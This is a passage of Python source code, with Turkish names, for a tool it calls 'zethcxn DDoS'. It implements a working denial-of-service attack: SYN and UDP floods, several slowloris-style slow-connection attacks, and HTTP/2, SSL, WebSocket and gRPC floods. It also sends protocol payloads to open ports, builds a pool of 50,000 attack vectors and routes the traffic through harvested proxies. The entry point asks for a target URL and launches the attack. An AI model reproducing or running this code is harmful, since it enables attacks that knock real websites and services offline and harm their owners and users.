                    c=h2.connection.H2Connection(config=cfg)
                    c.initiate_connection(); w.write(c.data_to_send()); await w.drain()
                    sid=c.get_next_available_stream_id()
                    hdrs=[(":method",metot),(":scheme",self.sema),(":authority",self.host),(":path",self.yol)]
                    for k,v in baslik_uret(self.host,metot).items():
                        if not k.startswith(":"): hdrs.append((k,v))
                    c.send_headers(sid,hdrs,end_stream=True); w.write(c.data_to_send()); await w.drain(); w.close()
                    self._say("http2")
                except Exception: self._say("http2_hata",0)

    async def _syn(self):
        async with self.sem:
            if raw_syn(self.host,self.port): self._say("syn")
            else: self._say("syn_yetkisiz",0)

    async def _udp(self,boyut=None):
        async with self.sem:
            try:
                s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM); s.setblocking(False)
                s.sendto(os.urandom(boyut or random.randint(512,4096)),(self.host,self.port)); s.close(); self._say("udp")
            except Exception: self._say("udp_hata",0)

    async def _slow_head(self):
        async with self.sem:
            try:
                s=socket.socket(); s.setsockopt(socket.IPPROTO_TCP,socket.TCP_NODELAY,1)
                await asyncio.get_event_loop().sock_connect(s,(self.host,self.port))
                for _ in range(80):
                    s.sendall(f"GET /{rm(8)} HTTP/1.1\r\nHost: {self.host}\r\nUser-Agent: {yeni_ua()}\r\nX-a: {rm(4)}\r\n".encode())
                    await asyncio.sleep(0.05); self._say("slow_head")
                s.close()
            except Exception: self._say("slow_head_hata",0)

    async def _slow_body(self):
        async with self.sem:
            try:
                s=socket.socket(); await asyncio.get_event_loop().sock_connect(s,(self.host,self.port))
                s.sendall(f"POST /{rm(8)} HTTP/1.1\r\nHost: {self.host}\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 999999999\r\n\r\n".encode())
                for _ in range(300): s.sendall(b"a"); await asyncio.sleep(0.02); self._say("slow_body")
                s.close()
            except Exception: self._say("slow_body_hata",0)

    async def _slow_read(self):
        async with self.sem:
            try:
                s=socket.socket(); await asyncio.get_event_loop().sock_connect(s,(self.host,self.port))
                s.sendall(f"GET / HTTP/1.1\r\nHost: {self.host}\r\n\r\n".encode())
                for _ in range(50):
                    try: s.recv(1)
                    except Exception: break
                    await asyncio.sleep(0.05)
                s.close(); self._say("slow_read")
            except Exception: self._say("slow_read_hata",0)

    async def _slow_conn(self):
        async with self.sem:
            try:
                s=socket.socket(); await asyncio.get_event_loop().sock_connect(s,(self.host,self.port))
                await asyncio.sleep(2); s.close(); self._say("slow_conn")
            except Exception: self._say("slow_conn_hata",0)

    async def _slow_range(self):
        async with self.sem:
            try:
                s=socket.socket(); await asyncio.get_event_loop().sock_connect(s,(self.host,self.port))
                s.sendall(f"GET / HTTP/1.1\r\nHost: {self.host}\r\nRange: bytes=0-{1<<20}\r\n\r\n".encode())
                for _ in range(60):
                    try: s.recv(1)
                    except Exception: break
                    await asyncio.sleep(0.05)
                s.close(); self._say("slow_range")
            except Exception: self._say("slow_range_hata",0)

    async def _ssl(self):
        async with self.sem:
            ctx=ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
            try:
                r,w=await asyncio.open_connection(self.host,self.port,ssl=ctx)
                w.write(b"GET / HTTP/1.1\r\nHost: "+self.host.encode()+b"\r\n\r\n"); await w.drain(); w.close(); self._say("ssl")
            except Exception: self._say("ssl_hata",0)

    async def _ws(self):
        async with self.sem:
            try:
                k=base64.b64encode(os.urandom(16)).decode()
                req=(f"GET {self.yol} HTTP/1.1\r\nHost: {self.host}\r\nUpgrade: websocket\r\n"
                     f"Connection: Upgrade\r\nSec-WebSocket-Key: {k}\r\nSec-WebSocket-Version: 13\r\n\r\n")
                s=socket.socket(); await asyncio.get_event_loop().sock_connect(s,(self.host,self.port))
                s.sendall(req.encode())
                for _ in range(100): s.sendall(b"\x81\x05hello"); await asyncio.sleep(0)
                s.close(); self._say("ws")
            except Exception: self._say("ws_hata",0)

    async def _grpc(self):
        async with self.sem:
            try:
                s=socket.socket(); await asyncio.get_event_loop().sock_connect(s,(self.host,self.port))
                for _ in range(100): s.sendall(b"\x00\x00\x00\x00"+os.urandom(1024)); await asyncio.sleep(0)
                s.close(); self._say("grpc")
            except Exception: self._say("grpc_hata",0)

    async def _servis(self,ip,port,proto,ptype):
        async with self.sem:
            try:
                p=payload(ptype)
                if not p:
                    # payload boşsa (bilinmeyen protokol) - gönderme
                    self._say(f"svc_{port}_bilinmeyen",0); return
                if proto=="tcp":
                    s=socket.socket(); s.settimeout(1); s.connect((ip,port)); s.sendall(p); s.close()
                else:
                    s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM); s.setblocking(False); s.sendto(p,(ip,port)); s.close()
                self._say(f"svc_{port}")
            except Exception: self._say(f"svc_{port}_hata",0)

    # ============ 50.000 VEKTÖR ============
    def _vektor_listesi(self):
        V=[]
        metotlar=["GET","POST","PUT","DELETE","PATCH","HEAD","OPTIONS","TRACE","CONNECT","PROPFIND","PROPPATCH","MKCOL","COPY","MOVE","LOCK","UNLOCK"]
        header_pool=["Range","If-None-Match","If-Modified-Since","X-HTTP-Method-Override","Accept","Accept-Language","Accept-Encoding","Connection","Cache-Control","Pragma","TE","Expect","Referer","Origin","X-Forwarded-For","Cookie"]
        # 1) HTTP metot × 100 path × 20 header = 32.000
        for m in metotlar:
            for i in range(100):
                path=f"/{rm(6)}"
                for j in range(20):
                    hdr={random.choice(header_pool): rhex(16)}
                    V.append((f"HTTP {m} p{i} h{j}", self._http, {"metot":m,"path":path,"hdr":hdr}))
        # 2) HTTP/2 = 12 × 200 = 2.400
        for m in metotlar[:12]:
            for i in range(200):
                V.append((f"HTTP/2 {m} #{i+1}", self._http2, {"metot":m}))
        # 3) SYN = 200
        for i in range(200): V.append((f"SYN volley #{i+1}", self._syn, {}))
        # 4) UDP = 12 boyut × 20 = 240
        for b in [64,128,256,512,1024,1500,2048,4096,8192,16384,32000,65000]:
            for i in range(20):
                V.append((f"UDP {b}B #{i+1}", self._udp, {"boyut": b}))
        # 5) Slow = 5 × 200 = 1.000
        for i in range(200): V.append((f"Slow head #{i+1}", self._slow_head, {}))
        for i in range(200): V.append((f"Slow body #{i+1}", self._slow_body, {}))
        for i in range(200): V.append((f"Slow read #{i+1}", self._slow_read, {}))
        for i in range(200): V.append((f"Slow conn #{i+1}", self._slow_conn, {}))
        for i in range(200): V.append((f"Slow range #{i+1}", self._slow_range, {}))
        # 6) SSL = 500
        for i in range(500): V.append((f"SSL #{i+1}", self._ssl, {}))
        # 7) WS = 400, gRPC = 400
        for i in range(400): V.append((f"WS #{i+1}", self._ws, {}))
        for i in range(400): V.append((f"gRPC #{i+1}", self._grpc, {}))
        # 8) SADECE AÇIK portlar × 30 varyant = 5.940 (max)
        acik_portlar = sorted(self.acik_tcp) + [p for p in SERVIS if p in UDP_SET]
        for port in acik_portlar:
            ptype = SERVIS[port]
            proto = "udp" if port in UDP_SET else "tcp"
            for i in range(30):
                V.append((f"{ptype.upper()} {port}/{proto} #{i+1}", self._servis,
                          {"port":port,"proto":proto,"payload_tipi":ptype}))
        # 9) 50.000'e tamamla: HTTP varyantları (query/cookie/body rastgele)
        while len(V) < 50000:
            m=random.choice(metotlar)
            extra_hdr = {
                "X-"+rm(6): rhex(random.randint(8,32)),
                "X-"+rm(4): rm(random.randint(4,20)),
            }
            V.append((f"HTTP rot {len(V)}", self._http,
                      {"metot":m,"path":f"/{rm(random.randint(3,10))}","hdr":extra_hdr}))
        # Tam 50000'e kırp
        return V[:50000]

    async def _calistir(self,pm,index):
        connector=aiohttp.TCPConnector(limit=0,limit_per_host=0,ssl=False,force_close=False,enable_cleanup_closed=True)
        async with aiohttp.ClientSession(connector=connector,skip_auto_headers={"Accept-Encoding"}) as o:
            async def tek(f,k):
                try:
                    if f is self._http: await f(o,pm,**k)
                    elif f is self._http2: await f(pm,**k)
                    elif f in (self._syn,self._udp,self._slow_head,self._slow_body,self._slow_read,self._slow_conn,self._slow_range,self._ssl,self._ws,self._grpc):
                        await f(**k)
                    elif f is self._servis: await f(self.hedef_ip,**k)
                    else: await f(**k)
                except Exception: pass
            # Her proxy kendi kopyasını karıştırır
            yerel = list(self.vektor_sayaci)
            random.shuffle(yerel)
            bas=time.time()
            idx=0
            while time.time()-bas < self.sure:
                batch = yerel[idx:idx+self.es*4]
                if not batch:
                    random.shuffle(yerel); idx=0; continue
                await asyncio.gather(*[tek(f,k) for _,f,k in batch],return_exceptions=True)
                idx += self.es*4
            self.istatistik[f"proxy_{index}_bitir"]=self._toplam

    async def saldir(self):
        Bildirim.vurgu(f"Hedef: {self.hedef_url}")
        Bildirim.bilgi(f"Hedef IP: {self.hedef_ip} | DNS: {', '.join(self.dns_sunuculari[:3])}")
        Bildirim.vurgu(f"Proxy: {len(self.proxy_listesi)} | Süre: {self.sure}s | Eşzamanlı: {self.es}")
        # Pre-flight
        self.acik_tcp = await self._porta_dogrula()
        # Vektör havuzu
        self.vektor_sayaci = self._vektor_listesi()
        Bildirim.vurgu(f"Toplam gerçek vektör: {len(self.vektor_sayaci):,}")
        if _UVLOOP: Bildirim.ok("uvloop aktif")
        if _HTTPX: Bildirim.ok("httpx HTTP/2 aktif")
        Bildirim.ok("Per-request UA: aktif (fake_useragent)")
        Bildirim.ok(f"Pre-flight doğrulanmış port: {len(self.acik_tcp)} TCP + {len([p for p in SERVIS if p in UDP_SET])} UDP")
        print("-"*60)
        for i,(ad,_,_) in enumerate(self.vektor_sayaci[:25]):
            Bildirim.saldiri(i+1,ad)
        gorevler=[asyncio.create_task(self._calistir(p,i)) for i,p in enumerate(self.proxy_listesi)]
        await asyncio.gather(*gorevler,return_exceptions=True)
        print("-"*60)
        Bildirim.ok(f"Bitti. Toplam istek: {self._toplam:,}")
        toplam_vektor = len([k for k in self.istatistik if not k.endswith("_hata") and not k.startswith("proxy_")])
        Bildirim.bilgi(f"Aktif vektör kategorisi: {toplam_vektor} | Dağılım: {dict(Bildirim.S)}")
        if self._httpx is not None:
            try: await self._httpx.aclose()
            except Exception: pass

async def ana():
    print(BANNER)
    Bildirim.vurgu("zethcxn DDoS")
    hedef=input("Hedef URL: ").strip()
    if not hedef.startswith("http"): hedef="https://"+hedef
    try: sure=int(input("Süre (saniye): "))
    except ValueError: sure=120
    try: es=int(input("Eşzamanlı bağlantı: "))
    except ValueError: es=500
    avci=ProxyAvcisi(cikti="proxies.txt",hedef_adet=min(es,400),dogrula_adet=400)
    canli=await avci.avla()
    d=ZethDDoSElite(hedef,sure=sure,proxy_listesi=canli,es=es)
    await d.saldir()

if __name__=="__main__":
    try: asyncio.run(ana())
    except KeyboardInterrupt: Bildirim.uyari("Kullanıcı durdurdu.")
    except Exception as e: Bildirim.hata(f"Beklenmeyen hata: {e}")
